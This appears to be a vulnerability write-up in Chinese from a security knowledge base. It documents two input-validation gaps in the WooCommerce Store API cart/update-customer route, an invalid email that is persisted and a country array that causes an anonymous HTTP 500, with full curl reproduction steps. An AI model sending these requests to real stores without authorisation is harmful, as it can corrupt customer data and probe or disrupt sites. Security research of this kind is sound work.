# WooCommerce Store API /cart/update-customer 校验缺口（非法 email 持久化 + country 数组 500）

## 结论（两处实锤 + 一条已证否）
1. **非法 email 被接受并持久化**：`billing_address.email="not-an-email"` → HTTP 200，地址字段写入 `WC_Customer`，回读仍在。无格式校验。
2. **`country` 传数组 → HTTP 500**：`billing_address.country=["ZZ"]` 触发未捕获致命错误，返回 WP 通用 critical error 页；**登录态与匿名会话均可复现**。
3. **已证否（别再走）**：「先落库后校验」在该路由**不成立**。源码 `CartUpdateCustomer.php::get_route_post_response` 顺序为 sanitize（L143-145）→ `validate_address_params()`（L148）→ 错误直接 return（L150-152）→ `set_props()`（L154）→ `save()`（L214），校验严格早于写入；线上所有 400 用例回读后地址与 `totals` 零漂移（`totals` 恒 1000、`items_count` 恒 1）。不要再用「400 后仍落库」的叙事，会被源码与回读双向打脸。

## 前置
- WordPress + WooCommerce 10.x，Store API 可达（`GET /wp-json/wc/store/v1/cart` 返回业务 JSON，不是 Cloudflare 挑战页）。
- 写路由需要 **Nonce 头 + Cart-Token**：先 `GET /wp-json/wc/store/v1/cart`，从**响应头**取 `Nonce:` 与 `Cart-Token:`，每个响应后轮换。
- 缺陷 1/2 在登录 customer 会话（Basic Auth 应用口令）下可复现；**缺陷 2 匿名亦可**：匿名 `GET /cart` 拿 Cart-Token 后直接 POST，不带凭据、不带 Nonce。
- `curl -sk --noproxy '*'` 直连；`403 Attention Required` = 走了代理/出口被挑战，该样本作废。

## 复现步骤

### Step 0 取 Cart-Token / Nonce
```bash
H='https://<TARGET>'
curl -sk --noproxy '*' -u '<USER>:<APP_PASSWORD>' -D hdr.txt -o cart.json \
  "$H/wp-json/wc/store/v1/cart"
CT=$(grep -i '^cart-token:' hdr.txt | tr -d '\r' | awk '{print $2}')
NO=$(grep -i '^nonce:'      hdr.txt | tr -d '\r' | awk '{print $2}')
```

### Step 1 缺陷 1：非法 email 被接受
```bash
curl -sk --noproxy '*' -u '<USER>:<APP_PASSWORD>' \
  -X POST "$H/wp-json/wc/store/v1/cart/update-customer" \
  -H "Cart-Token: $CT" -H "Nonce: $NO" -H 'Content-Type: application/json' \
  -d '{"billing_address":{"first_name":"QaMailBad","last_name":"MailProbe","company":"MAILCO",
       "address_1":"555 Mailbad Way","address_2":"","city":"Badmail","state":"CA",
       "postcode":"90210","country":"US","phone":"2135550147","email":"not-an-email"}}'
#  → HTTP 200 / ~31938B，返回 cart 体，billing 已是提交值
curl -sk --noproxy '*' -u '<USER>:<APP_PASSWORD>' -H "Cart-Token: $CT" \
  "$H/wp-json/wc/store/v1/cart"
#  → 回读 billing first_name=QaMailBad / company=MAILCO / address_1=555 Mailbad Way / city=Badmail ⇒ 已持久化
```
判据：**200 + 回读一致**。只看 200 不够，必须回读。

### Step 2 缺陷 2：country 传数组 → 500
```bash
curl -sk --noproxy '*' -X POST "$H/wp-json/wc/store/v1/cart/update-customer" \
  -H 'Content-Type: application/json' \
  -d '{"billing_address":{"first_name":"A","last_name":"B","address_1":"1 x","city":"x",
       "state":"CA","postcode":"90210","country":["ZZ"],"phone":"2135550147","email":"a@b.co"}}'
#  → HTTP 500 / 285B
#    {"code":"internal_server_error","message":"<p>There has been a critical error on this website.</p>..."}
```
匿名版：先匿名 `GET /wp-json/wc/store/v1/cart` 取 `Cart-Token`（不带 `-u`、不带 `Nonce`），再发同一 body → 同样 500/285B。判据：**500 + 285B + `internal_server_error` + critical error 文案**，且换一个合法 country（字符串）立刻回到 200，构成单变量对照。

### Step 3 阳性对照（证明不是整站兜底）
```bash
curl -sk --noproxy '*' -X POST "$H/wp-json/wc/store/v1/checkout" \
  -H 'Content-Type: application/json' -d '{"payment_method":"nowpayments","billing_address":{...}}'
#  → 403 / 164B {"code":"woocommerce_rest_checkout_disabled"}（该路由被单独 gate，站点整体正常）
```

## 判据 / 常见失败原因
1. **400 `rest_invalid_param`**：说明参数被 args enum 层拦下（如 `country=ZZ`），属正常校验，不算缺陷；本条只认 200（缺陷 1）与 500（缺陷 2）。
2. **500 但站点整站 500**：先发 `GET /wp-json/wc/store/v1/products?per_page=1` 确认站点正常，再复现；并用合法 `country:"US"` 做同 body 对照。
3. **401/403**：缺 `Nonce`/`Cart-Token`，或走了代理触发 Cloudflare 挑战。匿名只发缺陷 2 时不需要 Nonce。
4. **回读没变化**：可能命中了缓存或另一个购物车（Cart-Token 每次响应会轮换，必须用最新值）。
5. 不同 WooCommerce 版本错误文案可能不同（有的返回 `woocommerce_rest_invalid_address`），但「非法 email 200 + 持久化」「country 数组 500」这两条判据形态稳定。

## 影响
- 非法 email 被写入客户地址簿，污染订单通知/发票/对账链路；若下游用该邮箱做身份键或发信目标，可造成投递失败或错投。
- `country` 数组导致的未捕获致命错误是稳定的**单请求 500 触发器**（匿名即可），可用于探测/放大 PHP 错误处理缺口；单独看危害低，但与缓存/日志/监控组合可做低成本噪声或暴露栈信息（本例未回显栈）。

## 关联
- WordPress/WooCommerce 匿名攻击面清单（版本泄露 / REST 未授权 / Store API nonce 写入 / XML-RPC）见 kb#399。
- WooCommerce Store API 订单 ID 存在性 oracle 见 kb#807；`/my-account/view-order/{id}` IDOR 见 kb#887。
- 检索词：WooCommerce、Store API、cart/update-customer、billing_address、country array、critical error、Cart-Token、Nonce。